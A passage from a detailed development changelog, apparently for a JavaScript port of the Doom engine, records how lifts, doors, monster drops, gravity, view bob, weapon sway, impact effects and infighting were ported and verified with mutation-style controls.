    read as a renderer that ignores `xOff`** — the view object carried `ang` where `renderFrame`
    reads `angle`, so every frame was empty with `wallPixels: 0`, and an undefined field is not an
    error anywhere. A frame-difference reading MUST be taken beside a non-zero pixel count.

    **`scrollBase` on the side is `baseLight`'s rule from 426**, for the same reason: the parsed
    level is shared between worlds and with the renderer, so a second world off one level starts
    where the first one's scroll reached unless the WAD's own offset is kept.

429. **The perpetual lift, its stop, and the blazing doors — the last three line specials the
    episode uses that the port lacked, plus two it had wrong.** `EV_DoPlat`'s `perpetualRaise`
    (`p_plats.c:233-249`), `EV_StopPlat` (`:294-307`), `P_ActivateInStasis` (`:276-289`) and
    `EV_DoDoor`'s blaze cases (`p_doors.c:195-215`). After this the episode's line specials are
    complete: measured after this change, **0 line specials across all nine maps have no row**, and
    the only sector specials left standing after the spawn are 5 (×55), 7 (×33), 9 (×41) and 16
    (×9) — the four a player walks on.

    **The perpetual lift is the only plat that is never removed.** Measured on E1M7 line 1225, tag
    42: it runs 136..216, visits 21 distinct floors over 900 tics and spends 424 of them at the top
    and 343 at the bottom, with its thinker still alive at the end. **Both counts are the clause and
    neither is**: a lift removed at the top and a lift that always resumes upward each report time
    at the top and none at the bottom after one descent. `--control perpetual-stops-at-the-top` and
    `--control perpetual-resumes-upward` are those two worlds.

    **Both bounds are clamped by the sector's own floor**, `low` down to it and `high` up to it, so
    a lift starting outside its neighbours' range still has a range to run in. **It starts in a
    random direction** (`P_Random() & 1`), which is the opposite of special 12's in-sync strobe
    (426) and is deliberate: a corridor of perpetual lifts does not move as one. **E1M7's own 53
    starts upward anyway**, so every reading taken from it holds over a port that dropped the
    random draw; the direction is read instead off a 53 planted on one tagged line of each map that
    has a clean one — three of the nine, starting `d`, `u`, `u`.

    **A stopped plat keeps its sector's `world.active` slot.** The original leaves it on
    `activeplats`, and that list is what `P_ActivateInStasis` searches — so dropping it would make
    a stop permanent. Here the visible damage runs the other way too: with the sector free, the next
    trigger builds a second thinker over the frozen one.
    `--control a-stopped-plat-loses-its-slot`.

    **A restart reports `fired: false`, and that is the original's answer.** `EV_DoPlat` calls
    `P_ActivateInStasis` BEFORE its sector loop and that loop skips a sector with `specialdata` —
    which a stopped plat still has — so it returns 0 having already restarted the plat. The clause
    reads `platsRestarted`; a clause reading `fired` here would read the wrong field.

    **`blazeRaise` is `openWaitClose` and `blazeOpen` is `open`, and 113 and 114 had them crossed
    over.** 113 is `blazeClose` and was an `openWaitClose`; 114 is `blazeRaise` and was an `open`.
    **E1M6 carries a 114**, so a door the episode uses stayed open for ever — a live defect on a
    real line, and from in front of it a door that worked. 107, 110, 115 and 116 were absent
    altogether, and 107 is used once on E1M6.

    **A close over a closed door moves nothing, so 107's door is opened first by a planted 109.**
    E1M6 line 2780's door is shut where the level starts: measured without the open it reports
    `-24 -> -24` in one tic, which a removed implementation reports identically. With it: -24 to 44
    in nine tics and back in nine, four times `VDOORSPEED` over 68 units.

    **The six locked switch doors were missing.** `EV_DoLockedDoor` (`p_doors.c:300-350`):
    133/135/137 are one-shot and 99/134/136 repeatable, all `blazeOpen`. E1M7 carries a 133 — a blue
    key switch that did nothing. The refusal is asserted beside the opening, because a row with no
    `key` opens for everyone and is identical on every other reading.

430. **A dead monster leaves the weapon it was carrying, and a dropped item is worth half a found
    one.** `P_KillMobj`'s drop switch (`p_inter.c:736-757`) spawns one item per armed type —
    MT_POSSESSED a clip, MT_SHOTGUY a shotgun, MT_CHAINGUY a chaingun, MT_WOLFSS a clip — and marks
    it `MF_DROPPED`. `DROPS` in `src/bin/doom.mjs` is that switch as data. Measured on E1M1: 14
    items from 29 monsters, 10 shotguns and 4 clips. Before this, every corpse was scenery and no
    figure anywhere said an item was owed, which is why the gate is a census of what the dead left
    (`--control the-dead-drop-nothing`).

    **`MF_DROPPED` is two separate arithmetics and the controls are two.** `P_TouchSpecialThing`
    calls `P_GiveAmmo(player, am_clip, 0)` for a dropped clip and `1` for a found one, and
    `P_GiveAmmo` reads `num ? num * clipammo[ammo] : clipammo[ammo] / 2` — 5 bullets against 10.
    `P_GiveWeapon`'s own comment is "give one clip with a dropped weapon, two clips with a found
    weapon", a separate line giving 4 shells against 8. Collapsing either leaves the floor looking
    right and doubles the supply. `--control a-dropped-clip-is-a-full-clip` and
    `--control a-dropped-weapon-is-a-found-weapon`.

    **The item goes on the WORLD's list and never on `level.things`.** The parsed level is shared
    between worlds and with the renderer (426, 428), and `placeThings` has already binned that
    array — so a clip pushed there is on the floor of every later world off the same map, drawn
    without having been dropped. `--control a-drop-joins-the-maps-own-things` measures 14 extra
    pickups in a second parse of E1M1.

    **A drop is drawn by the same pass as the level's own things, not a second one.** A drop is a
    thing object with an item's type, so `taken`, `absent` and the sprite lookup all read it
    correctly; `addSprites` concatenates the world's bin onto the level's.
    `--control drops-are-not-drawn` is the world where the item is collectable and invisible, and
    every count in `bench/m37-doom/fight.mjs` about dropping, collecting and halving holds there.

    **The viewpoint is 220 units away and not 72, measured.** A clip sits ON the floor, so from
    close up it is below the view: the frame is identical with the item and without it at 72, 96
    and 160 units, and differs by 8 pixels at 220. A fixture that cannot see its subject reports a
    renderer that ignores it.

    **`sharedLevelDrops` was an inert reading and is recorded rather than quietly replaced.** It
    read a second world's own `drops` list, which is empty in every world — including one where
    fourteen clips have been pushed onto the shared map. The control declared it and the gate
    refused the run, which is the right failure. What a later world offers a player is collectable
    things, so the reading is now this map's pickup count against a second parse of the same map.

    **Four controls in three rigs had gone stale under earlier commits, and this change's sweep is
    what found them.** None was caused by the drop work: `furniture-without-a-radius` (415 rewrote
    the mapping around a `spr` local, 0 matches), `switches-never-change` (424 added `TRIG.SHOOT`
    to the guard, 0 matches), `secret-never-spent` (425 added a second `sec.special = 0;` at the
    same indent, 2 matches) and `pain-is-one-state`, whose declaration over-reached once 412
    removed target switching — the walk block's 400 tics record 0 flinches, so pain length cannot
    reach it, and `walkedFromSpawn`/`livePixels` are moved to `mustHold` rather than dropped. A
    needle matching 0 or 2 times refuses the run, which is the right failure; what finds it is
    sweeping EVERY control after any change to the file they patch, not only the ones the change
    is about.

431. **`P_TryMove` does not own `thing->z`, and this port's did — so nothing in the game ever
    fell.** `P_TryMove` (`p_map.c:450-517`) writes `floorz`, `ceilingz`, the position and the
    sector links, and leaves the height to `P_ZMovement` (`p_mobj.c:246-349`), which runs once a
    tic under `P_MobjThinker`'s own gate: `if (mo->z != mo->floorz || mo->momz)`. Assigning the new
    floor inside the move made every step a teleport. Three symptoms, which look unrelated: a player
    walked off a 128-unit ledge and ARRIVED at the bottom in the same tic, a monster whose step took
    it over a pit stood in the air above it, and the Lost Soul — whose whole behaviour is to rise to
    the player's eye — sat on the floor. Nothing raises an error in any of the three.
    `--control a-step-is-a-teleport` is the tree as it shipped.

    **The first tic of a fall is `-GRAVITY * 2` and not `-GRAVITY`.** The floor test is `<=` and
    the gravity branch is its `else`, so a thing resting on the floor takes no gravity and `momz`
    stays 0; the original special-cases exactly that case. Measured from 64 units: the heights
    visited are `64,64,62,59,55,50,44,37,29,20,10,0`, eleven tics. Dropping the special case gives
    `64,64,63,61,58,54,49,43,36,28,19,9,0` and twelve — one tic slower on every fall in the game,
    with no picture and no error to show for it. `--control gravity-has-no-first-tic`.

    **A player one radius past a ledge is STANDING, not falling, and both populations are
    asserted.** `checkPosition` answers with the higher of two floors while the box straddles the
    line, which is Doom's hanging-at-the-edge behaviour. Over 535 ledges with a drop across five
    maps, 486 steps are accepted: 257 are still on the high floor and 229 fall, with 2,949 tics of
    falling and a longest fall of 46 tics. All 486 end standing on a floor — which is why
    `ledgesLandedOnTheirFloor` is the reading `a-step-is-a-teleport` must NOT move: a teleporting
    step ends with the thing on its floor too, and what separates the two worlds is whether a tic
    was spent getting there.

    **`MF_FLOAT` and `MF_NOGRAVITY` are two flags doing two jobs, and the controls are two.**
    Floating is the target-seeking branch; no-gravity is what the else-branch skips. Episode one has
    no Cacodemon, but the Lost Soul carries the same pair and appears on E1M6 and E1M7. Measured: it
    rises from -64 to -4 in 15 steps against a target eye of 28, which is exactly where
    `dist < delta * 3` stops being true at 96 units — and with no target it does not move at all,
    floating being a chase and not a buoyancy. `--control nothing-floats` and
    `--control a-floater-has-gravity`; the second moves the rise as well as the fall, because a
    floater with gravity climbs `FLOATSPEED` and is pulled back the same tic, so it never settles.

    **`P_AproxDistance` is cited here and is not Doom's distance everywhere else.** The float
    branch compares a distance against `delta * 3`, and the comparison is only Doom's if the
    distance is `dx + dy - (min >> 1)` rather than a hypotenuse. The port's other distances are
    still `Math.hypot` — `P_CheckMissileRange` rolls against one, so converting those sites changes
    how often a monster fires and owes its own measurement. Stated rather than left to look like an
    omission.

    **A player in the air cannot steer.** `P_MovePlayer` (`p_user.c:156-163`) computes
    `onground = (mo->z <= mo->floorz)` and gates both thrusts on it; the TURN is not gated, Doom
    letting a player look around in mid-air. Before this there was no air, so the gate was
    unreachable and its absence invisible. `--control thrust-in-the-air`.

    **Missiles are deliberately not run through `zMovement`.** `P_ZMovement` explodes an
    `MF_MISSILE` that reaches a plane, and this port integrates missiles in `runMissiles` with
    their own `P_ExplodeMissile` call. A second explosion path here would be a second definition of
    what hitting a floor means.

    **What the view owes is not built here.** `P_ZMovement` reports the smooth step-up and the hard
    landing rather than applying them — `P_CalcHeight`'s `viewheight`, `deltaviewheight` and the
    16-unit walk bob are a separate piece of work, and the eye currently rides at a constant 41
    units above `z`.


432. **A live frame stopped equalling a static render the moment the lights began to animate, and
    the page's pixel clause went red over a correct renderer.** `www/m37.html` samples a 5x5 lattice
    off the window's own canvas and compares each point against a reference it renders itself, which
    was an exact equality until 427 started `p_lights.c`'s thinkers. The report was
    `(213,33) got rgba(0,0,35,255) want rgba(0,0,47,255)` — the same surface one `COLORMAP` row
    darker, which is the feature working. It was proved introduced rather than latent by running the
    gate at `b002793`, where it is 34 of 34 with 25 of 25 pixels.

    **The repair is a BOUND and not a tolerance.** Each thinker publishes its own
    `minlight`/`maxlight`, so the page renders the reference once per light level across their union
    and collects, per sample point, the SET of colours the renderer produces there. A point no
    animation can reach keeps exactly one colour and is still asserted exactly. Measured on E1M1:
    nine animating sectors, light 120..192, 73 renders, 24 points with one colour and one with two
    — and the program's `rgba(0,0,35,255)` is in that point's set. A tolerance would have accepted
    any nearby colour at all 25.

    **The width of the bound is itself a clause**, because a bound that may widen unnoticed is a
    tolerance with extra steps: `the lights reach one sampled point of twenty-five, and nine
    sectors` asserts both figures, and the comparison clause above it would stay green through any
    growth in either. The figures agree across engines — Chrome at dpr 2 and Firefox at dpr 1 both
    read nine and one.

    **The bounds come off a THROWAWAY world built on a second parse of the same map.** `makeWorld`
    spawns mobjs and marks `th.mo` on the level's things, and a thing with a mobj is drawn from its
    mobj and never from its map entry (398) — so a world built on the reference's own level would
    silently drop every monster from the picture the clause is about.

    **Two rig defects were found by this red and are not part of it.** The Firefox gate
    (`bench/m37-doom/firefox-doom.py`) drove at whatever work area Firefox happened to give it —
    1070x399, 1086x564 and 1304x564 across runs — and asserted that its click had focused *a*
    `.surface` by class name.
    The desktop carries two: `files` is a surfaced process whose canvas fills the work area. So at
    some layouts the real keys went to `files` while doom went on drawing its own batches, and the
    gate reported `trusted keys: 0 of 25 lattice points changed` over a product that was fine. The
    fix is a pinned 1400x900 viewport and an IDENTITY test against doom's own 320x200 surface; at
    1086x604 the new assertion refuses with the window it actually hit, which is the reading the
    class-name test could not produce.

    **And the control's declaration was stale in a way `scripts/check.py` had already corrected.**
    `FRAME_ROW_MOVES` still named `and the sample is not one flat colour`, which that control's own
    `why` dropped as its third correction: the alpha clause reads one point per strip, and this
    patch draws strip 0 CORRECTLY, so the broken world still shows that strip's five sampled
    columns. Both engines measure 6 distinct colours over 25 matches, agreeing to the digit. A
    declaration that over-reaches refuses a correct tree.

433. **The eye rode at a constant 41 units, so a step up was a jump cut, a hard landing had no
    recoil, and walking had no gait at all.** `P_CalcHeight` (`p_user.c:76-143`) is the whole of
    where the eye sits, and none of it existed: the renderer was handed `z + VIEW_HEIGHT` and had
    no way to know. Three absences with no error anywhere, because a frame drawn from a frozen eye
    is a correct frame of a wrong camera — every geometry clause in six rigs stayed green through
    all of it.

    **`bob` is computed before the airborne test, and the original says why.** Its comment is
    "needs to be calculated for gun swing even if not on ground". A port that returns early in
    mid-air freezes the weapon as well as the eye, so the order is load-bearing rather than
    incidental. Measured: an airborne eye is exactly `z + viewheight` with `bob` still non-zero.

    **The walk cycle is 20.03 tics and not 20, and the period cannot show it.** The phase is
    `(FINEANGLES/20*leveltime)&FINEMASK`, which is INTEGER division — 409, not 409.6 — so the cycle
    is 8192/409 and the phase slips 12/8192 of a turn every twenty tics. Writing it as
    `sin(2*PI*leveltime/20)` is the plausible simplification and **both forms measure a period of
    20 tics**, because 20.03 rounds to 20 over one cycle. The clause asserting the period therefore
    proves nothing about the constant, and says so. What separates them is the phase fifty cycles
    in: at tic 1000 the real form puts the eye at 38.656 where the naive one is at 41, its
    crossing. `--control the-bob-has-a-round-period` moves that one reading and nothing else, which
    is the finding and not a weakness. The clause was written asserting a period of 21 first — a
    guess at the measurement rather than the measurement — and it was taking the measurement that
    showed the period was the wrong question.

    **The smooth step up and the landing squat are written by `P_ZMovement`, not by its caller.**
    `p_mobj.c:251-257` lowers `viewheight` by the step the body did not climb and sets
    `deltaviewheight = (VIEWHEIGHT - viewheight) >> 3`; `:306` sets it to `momz >> 3`, negative, so
    the eye drops before it climbs. This port reported both and let the program loop apply them,
    which was a second copy of two lines — and worse, a copy **no control patching `zMovement`
    could reach**. The rig's own step fixture had a third copy for the same reason. Both are gone:
    `zMovement` applies, the loop counts, and `--control a-step-is-a-cut` and
    `--control a-landing-has-no-squat` each move their own readings.

    **Both `>>3` divisions are exact here**, so the fixed-point shift loses nothing: `momz` is
    always an integer multiple of `GRAVITY`, and `VIEWHEIGHT - viewheight` is always a multiple of
    `FRACUNIT/4`. Stated because a shift that truncates and a division that does not are the same
    line of code, and a later change to either term would make them differ silently.

    **The airborne branch computes a ceiling clamp and discards it, and that is transcribed.**
    `p_user.c:99-105` sets `viewz` from `VIEWHEIGHT`, clamps it to `ceilingz-4`, then overwrites it
    with `z + viewheight` without clamping again. Tidying the dead store would hold the eye below a
    ceiling in mid-air where Doom does not — a difference a reader jumping under a low ceiling
    sees, so the quirk is kept and named.

    **The low clamp's restart is reachable only from a deep fall, and what it buys is a duration.**
    At half height a non-positive `deltaviewheight` is forced to 1 (`p_user.c:126-130`). A 64-unit
    fall lands at -11 a tic, bottoming the eye at 36.5 against a floor of 20.5, so it never reaches
    the branch at all; a 400-unit fall lands at -28, giving a delta of -3.5 and reaching exactly
    20.5. The depth and the recovery are **the same in both worlds** — the quarter-unit increments
    carry even -3.5 back through zero eventually — so the only reading that moves is the dwell: one
    tic against seven. `--control the-eye-stays-down` was declared on the depth and the recovery
    first, and the gate refused the run, which is what sent the fixture after the duration.

    **The deep-fall fixture drops the FLOOR rather than raising the player.** `z + 400` puts the
    head through the spawn room's ceiling, where `zMovement`'s own clip pulls it back and spends
    `momz`: the first attempt measured a landing speed of -12 from a notional 400-unit fall, which
    is the 64-unit fall's own figure wearing a bigger number.

    **The bob is sampled at the speed the port's own thrust reaches, with the velocity then held.**
    Computing a terminal speed from `FORWARD_ACCEL` and `FRICTION` would restate the program's
    arithmetic, and a round number would measure the bob of a speed no reader can walk at — so the
    fixture presses forward for twenty tics and reads 6.498 units a tic off the result. The
    velocity is held across the 128-tic sample rather than the walk continued, because a blocked
    move zeroes the velocity on that axis and the trough would be the bob of a player stopping.
    Measured at that speed: amplitude 10.555 units about a rest height of 41.

    **`www/m37.html`'s reference eye is `z + VIEW_HEIGHT` and now agrees with the program only
    because the sample is taken STANDING.** A stationary player has no momentum, so `bob` is zero
    and `calcHeight` returns exactly `z + 41`; the page's 25 points still match to the colour. That
    is a dependency and not a coincidence — a page that sampled after its own typing would be
    comparing a bobbing eye against a frozen one and would report 432's symptom again, from a
    different cause. Measured: 35 of 35 in Firefox with 25 of 25 pixels, unchanged across this
    work.

    **What the eye still owes.** `A_WeaponReady` (`p_pspr.c:330-333`) swings the gun from the same
    `bob`, and at a DIFFERENT rate — 128 a tic against the eye's 409, with the vertical folded
    through `&(FINEANGLES/2-1)` so the gun dips twice per horizontal sweep and never rises above
    its rest. A port sharing one constant between the two would be wrong about both. It is a
    separate change with its own measurement, not part of this one.

434. **The gun swings off the same `bob` as the eye and at a different rate, and sharing one
    constant between them is wrong about both.** `A_WeaponReady` (`p_pspr.c:330-333`) steps the
    weapon's angle by 128 a tic where `P_CalcHeight` steps the eye's by `FINEANGLES/20`'s 409. The
    gun therefore sweeps once per 64 tics against the stride's 20 — measured, off the sway's own
    sign changes rather than off the constant. At 409 the gun would sway more than three times too
    fast and the picture would still be a gun swaying with the walk, which is why the clause is the
    PERIOD and not the presence of movement. `--control the-gun-shares-the-eyes-rate` is that
    world.

    **The vertical is folded through `& (FINEANGLES/2 - 1)` before the sine is read, and the fold
    does three things at once.** It makes the dip twice as frequent as the sweep, it keeps the
    offset non-negative — sine over 0 to pi — so the gun drops from rest and never rises above it,
    and it HALVES the travel. The third was got wrong first: the control was declared as leaving
    the vertical span alone, on the reasoning that a fold changes direction and not distance, and
    the gate refused the run. Sine over a full turn spans -1 to +1 where its first half spans 0 to
    1, so dropping the mask doubles the vertical travel from 10.555 to 21.11.
    `--control the-gun-has-no-fold`.

    **The spans are asserted against `bob` and not against constants.** `FixedMul(bob, cos)` spans
    twice the bob across and the folded sine spans one bob down: measured 21.11 and 10.555 at a
    walking speed of 6.498 units a tic. A port whose amplitude came from anywhere but `bob` agrees
    with a literal and not with this.

    **`psp->sx` rests at `FRACUNIT` and not at zero**, one unit right of centre — a unit a port
    writing 0 loses silently.

    **A firing weapon holds its offsets, because `A_WeaponReady` is the READY state's action.** Not
    an optimisation and visible: a gun frozen mid-recoil does not sway, which is what makes a burst
    read as a burst rather than a stroll. Both halves are asserted, frozen during the chain and
    moving again after it, because "it never moves" satisfies the first alone.
    `--control the-gun-sways-while-firing`.

    **`psy` is a DELTA from this port's own psprite origin and never vanilla's absolute
    `WEAPONTOP`.** `pspriteOrigin` derives the rest row from the FRAME, this view being 200 rows
    with the bar drawn over it rather than vanilla's 168 with the bar below. Adding `WEAPONTOP`'s
    32 units on top of a frame-derived origin would hang the gun 32 rows lower than its own anchor,
    which is the shape of the defect that first put the hand across half the screen.

    **The sway is written once a tic in the player's think and only READ by the renderer**, which
    is `P_MovePsprites`' own placement — after `P_CalcHeight`, so it reads the `bob` that call just
    computed. The order is load-bearing rather than alphabetical, and the renderer decides nothing
    about the gait, as `R_DrawPSprite` decides nothing.

    **A driven key press must be HELD across a tic, and this is why `scripts/bidi.py` grew
    `hold_key`.** `bidi.press` puts the keyDown and the keyUp in one `input.performActions` with
    nothing between them, so a page that reads key state once a frame can see both records in a
    single poll and conclude the key was never held. `src/bin/doom.mjs` turns once per tic HELD, so
    that is zero turn — and it is a race, not a defect, because vanilla's `G_BuildTiccmd` reads the
    current key state at tic time and drops a tap spanning no tic boundary too. It was found as an
    intermittent: the same tree gave `0 of 25 lattice points changed` in one run and `20 of 25` in
    the next, with the focus assertion passing in both and the program drawing throughout. Holding
    each press for 60 ms against a 28 ms tic makes the span structural rather than probabilistic:
    23, 22 and 23 of 25 over three runs, with 102 to 103 further batches against the tapped form's
    57 to 59. The pause rides INSIDE the action list so the driver owns the timing and no other
    input can interleave.

    **And the comment that explained the spacing had been severed from its subject** by the
    viewport rows added in 432, which is the hazard `CLAUDE.md` names about putting a row between a
    comment's head and its continuation. Both are restored to adjacency here.

435. **Doom's four surrounding-height searches are seeded with four different values, and this port
    seeded all three it has with a fourth behaviour belonging to none of them.** Each answered over
    the neighbours and fell back to the sector's own height when no neighbour was found. The
    originals:

    - `P_FindLowestFloorSurrounding` (`p_spec.c:270-289`) seeds `sec->floorheight`, so the sector's
      own floor is IN the comparison and a sector lower than every neighbour answers itself.
    - `P_FindHighestFloorSurrounding` (`:297-316`) seeds `-500*FRACUNIT` — the own floor is NOT in
      the comparison.
    - `P_FindLowestCeilingSurrounding` (`:383-405`) seeds `MAXINT`, which as a `fixed_t` is
      32767.99998 units.

    **Only the first needs no degenerate geometry to bite, and it is a floor moving the wrong
    way.** Measured over 1380 sectors across five maps: 35 are lower than every neighbour they share
    a line with, and all 35 now answer their own floor where they answered the lowest neighbour
    before. E1M1's sector 6 sits at 176 with its lowest neighbour at 192, so a
    `lowerToLowestFloor` there RAISED the floor 16 units — under a line whose whole name is "lower".
    `--control lowest-takes-the-neighbour`; the census itself holds in both worlds, being a property
    of the map and not of the search, so a rig that counted basins would have scored the old world
    as correct.

    **The other two seeds are transcribed and NOT measured, and the clause says so with a number.**
    They differ from an own-height fallback only for a sector sharing no two-sided line, and five
    maps contain none — `sectorsWithNoTwoSidedLine` is 0. So that clause is an assertion over two
    constants: it inverts and fires and proves only that the figures are the figures. Stated rather
    than left to look like coverage.

    **`turboLower` is not `lowerFloor` at four times the speed.** It is the only case in
    `EV_DoFloor` where a destination is adjusted after it is found:
    `if (floordestheight != sec->floorheight) floordestheight += 8*FRACUNIT` (`p_floor.c:307-315`),
    so a turbo-lowered platform stops eight units above the highest surrounding floor and leaves a
    lip. Measured on both of episode one's reachable specials: 36 on E1M4 and 71 on E1M2 each take
    a sector from 80 to -40 over a surrounding -48, a gap of exactly 8, in 30 tics. The reading is
    the GAP and not the height, because a height agrees with a constant.

    **The guard is a second clause because the two halves fail in opposite directions.** Without
    the lip the platform sits flush; with the lip applied unconditionally a sector already at that
    height is RAISED eight units. Both controls exist and each moves one reading
    (`--control turbo-lower-has-no-lip`, `--control turbo-lower-always-lips`) — and the headline
    clause holds through the second, since its two real sectors are not at rest.
    `turboLowerAtRestTics` was declared as moving there and the gate refused the run: an 8-unit
    rise at `FLOORSPEED * 4` takes two tics and so does the no-op, the thinker running once and
    retiring, so the durations coincide and only the DISTANCE discriminates.

    **It is its own kind and not a speed.** The four rows carrying it — 36, 70, 71 and 98, which is
    exactly Doom's set, verified against `p_spec.c:642`, `:911` and `p_switch.c:415`, `:594` — were
    told apart from a plain lower by their `speed` override, and a behaviour inferred from a speed
    is a behaviour nothing declares. Special 102 is `lowerFloor` and correctly keeps no lip.

    **`close30ThenOpen` waits `35*30` tics and reopens to its OWN ceiling.** Two differences, both
    in `p_doors.c`: `door->topcountdown = 35*30` (`:144`) is thirty seconds where `VDOORWAIT` is
    four, and `door->topheight = sec->ceilingheight` (`:314`) is read at spawn while the door is
    still up, where every other kind takes `P_FindLowestCeilingSurrounding(sec) - 4*FRACUNIT`.
    Giving this one the shared figure reopened it to a height it never closed from — on a sector
    whose neighbours are higher, a door that opens FURTHER than it ever was.

    **Both of those are unexercised here, and the census is the evidence.** Episode one carries no
    special 16 and no 76, counted in the same sweep that found 7 of special 36 and 9 of 71, so the
    zero is a reading rather than an absence of one.

436. **A shot left no mark on the world, and nothing in the engine could see it.** `P_SpawnPuff`
    (`p_mobj.c:811-831`) and `P_SpawnBlood` (`p_mobj.c:838-858`) are what `PTR_ShootTraverse` calls
    at an impact (`p_map.c:968`, `:1006-1008`), and this port called neither. The damage landed,
    the monster flinched, and the point of impact was blank — a reader firing at a wall got no
    feedback at all, which was reported from the product. Every figure about hitting and killing
    was correct, which is why no existing clause saw it.

    `MT_PUFF` and `MT_BLOOD` (`info.c:2070-2119`) are mobjs with `MF_NOBLOCKMAP`, so neither is in
    the blockmap and neither collides with anything. They are kept on `world.splats`, a fourth list
    beside `mobjs`, `missiles` and `drops`, and drawn through the vissprite path a missile already
    uses — the same drawsegs clip them and the same sector lights them. `runSplats` has no
    collision pass, and the height goes through `zMovement` rather than a local integrator so the
    floor and ceiling clauses have one definition.

    Five details are each a quiet failure, and a port that drops any one of them still draws a
    sprite:

    - **The impact is pulled back along the ray**, 4 units at a wall and 10 at a thing
      (`p_map.c:951`, `:997`). Doom writes it as a correction to the fraction —
      `in->frac - FixedDiv(4*FRACUNIT, attackrange)` — so the distance is in map units and the same
      at every range. Spawned at the intersection itself the mark is buried in the surface, with
      half its columns behind the wall (`--control a-mark-in-the-wall`, which moves
      `wallPuffPullBack` alone and leaves the pixel count untouched).
    - **A punch enters the chain two states in.** `if (attackrange == MELEERANGE)
      P_SetMobjState(th, S_PUFF3)`, with the comment "don't make punches spark on the wall". The
      RANGE is the test; there is no melee argument (`--control a-punch-sparks`).
    - **Blood starts further down its chain the less the shot did**, at two thresholds:
      13 and up at `S_BLOOD1`, 9 to 12 at `S_BLOOD2`, under 9 at `S_BLOOD3` (`p_mobj.c:855-857`).
      So a shotgun pellet leaves the smallest mark in the game. Both edges of both thresholds are
      asserted, because an off-by-one boundary is the defect available (`--control
      blood-by-no-band`).
    - **`FF_FULLBRIGHT` is on `S_PUFF1` and on no other state of either.** `info.c` writes that
      frame as `32768`. So it is a STEP and not a per-kind flag: carried as a flag it lights all
      four frames of every puff.
    - **Blood falls and a puff does not.** `MT_BLOOD`'s flags are `MF_NOBLOCKMAP` alone and
      `MT_PUFF`'s add `MF_NOGRAVITY`, so a drop is thrown up at two and lands while a puff rises at
      one and expires in the air (`--control blood-does-not-fall`).

    **The frame letters are the STATE chain's and not the sprite's**, which differ for blood:
    `S_BLOOD1` is frame 2 and `S_BLOOD3` is frame 0, so the drop shrinks. Written in sprite order
    it runs backwards, growing, and still draws.

    **A hitscan now consumes `P_Random`, and that re-coupled three unrelated readings.** Each
    spawner reads the table three times — twice for the height jitter
    (`z += ((P_Random()-P_Random())<<10)`, a sixty-fourth of a unit a count) and once for
    `tics -= P_Random()&3`. So a world that makes no marks does not take those reads and every
    later roll lands on a different byte. `--control no-mark-at-all` therefore moves `pullsToKill`,
    `ammoSpent` and `livePixels` as well as its own eighteen, and `--control wall-after-thing` —
    which changes which intercept a shot resolves — stopped holding `walkedFromSpawn` and
    `livePixels`, its FOURTH wrong declaration and the only one caused by a later change rather
    than a misreading. The coupling is `PTR_ShootTraverse`'s own and is not withdrawable; the
    declarations are what moved. The kill clause asserts a RANGE off the target's hit points, which
    is why 12 pulls against 13 is inside it.

    **A reading taken beside the patch instead of through it verified nothing.** `bloodBands` first
    called `bloodStepFor` in the rig and handed the answer to `spawnSplat`, while the control that
    collapses the bands patches `markHit`'s call — so the reading shared no code with the patch and
    scored a collapsed engine as correct. "Attached to nothing", the second species in
    `CLAUDE.md`'s list, found by running the control rather than by reading it.

    **The melee fixture measured nothing on its first run.** A fist reaches 64 units and E1M1's
    spawn has no wall within 64 in any of 64 headings, so `meleePuffFirstFrame` was the empty
    string in both worlds. It now casts the full attack range, steps to inside arm's reach of what
    it found, and punches along the same heading; `meleeSpotFound` is the reading that says it got
    there, and it HOLDS under every control.

    `bench/m37-doom/fight.mjs` is the gate: 80 clauses and five new controls. `door-to-own-ceiling`
    in `bench/m37-doom/specials.mjs` was repointed in the same change — 435 split the expression its
    needle named, and the rig refused the run (exit 4) rather than reading an unpatched tree.

437. **A hurt monster turned on the reader whatever had hurt it, so there was no infighting.**
    `P_DamageMobj`'s target block (`p_inter.c:906-915`) sets `target->target = source`; this port
    set `world.player`. Doom's most recognisable emergent behaviour — a crowd tearing itself apart
    in a crossfire — was simply absent, and no clause saw it, because the monster still woke, still
    chased and still fired. All of that happened, at the wrong thing. Every reading added for this
    is an IDENTITY, not a count of activity.

    The block is four gates and each one changes the answer:

    - **`!target->threshold` is what makes a switch STICKY.** `threshold` is set to `BASETHRESHOLD`
      (100, `p_local.h:61`) on a switch and counted down one per chase tic by `A_Chase`
      (`p_enemy.c:680-690`), so a monster already intent on something keeps it for about three
      seconds. Without it a crowd under fire all converge on whoever shot last, which is the
      opposite of the mechanism's purpose (`--control the-newest-bullet-wins`).
    - **A dead target clears the threshold at once rather than counting it down**, so a monster
      whose quarrel is settled is free immediately. The decrement and the clear are separate
      failures: a port that takes the threshold but never runs it leaves a monster intent on its
      first attacker for the rest of the level (`--control a-threshold-that-never-runs`).
    - **`source != target`**, so a splash does not turn a monster on itself.
    - **The two `MT_VILE` clauses are transcribed and unreachable here.** Episode one contains no
      Archvile, counted as `vilesInEpisodeOne` so the zero is a reading rather than an absence of
      one.

    **A missile's source is its OWNER and never the missile**: `P_DamageMobj (thing, tmthing,
    tmthing->target, ...)` (`p_map.c`). A port passing the projectile leaves a monster intent on a
    thing that is about to be removed.

    **`MF_JUSTHIT` is set INSIDE the pain branch, not beside it** (`p_inter.c:920-926`). It is what
    makes `P_CheckMissileRange` return true at once, so a monster whose pain roll failed gets no
    bypass — for a baron, four hits in five. This port set it unconditionally
    (`--control every-hit-fights-back`, which needs TWO needles, because moving a statement is not
    a substitution: deleting it alone leaves a third world the reading cannot tell from the right
    one).

    **Two of the four controls were declared wrongly and the runs corrected both.**
    `everything-blames-the-player` was declared to hold `heldThroughASecondShooter` on the
    reasoning that a target which never moves is trivially held; that is wrong about this reading,
    which asks whether the target is the first shooter, and in that world it is the player
    throughout. `the-newest-bullet-wins` was declared to move `thresholdClearedOnADeadTarget`; its
    fixture assigns the threshold before the chase tic and the dead-target branch clears it
    whatever the patch does, so the reading belongs to the other control.

    The count is published in two — `infights` for a monster that turned on another from no target
    or from another monster, `infightsTurned` for one that was intent on the PLAYER and has now
    switched away. The second is the figure a reader feels, and one count cannot tell it from two
    monsters quarrelling in a far room. `bench/m37-doom/fight.mjs` is the gate: 84 clauses.

438. **A reader standing on a ledge collected what lay in the pit below, and a corpse went on
    collecting.** `P_TouchSpecialThing`'s first two tests are a reach and a health check, and this
    port had neither:

        delta = special->z - toucher->z;
        if (delta > toucher->height || delta < -8*FRACUNIT) return;   // out of reach
        ...
        if (toucher->health <= 0) return;   // Dead thing touching.

    Measured over three maps before the guard was written: E1M1's rocket launcher sits at z -160
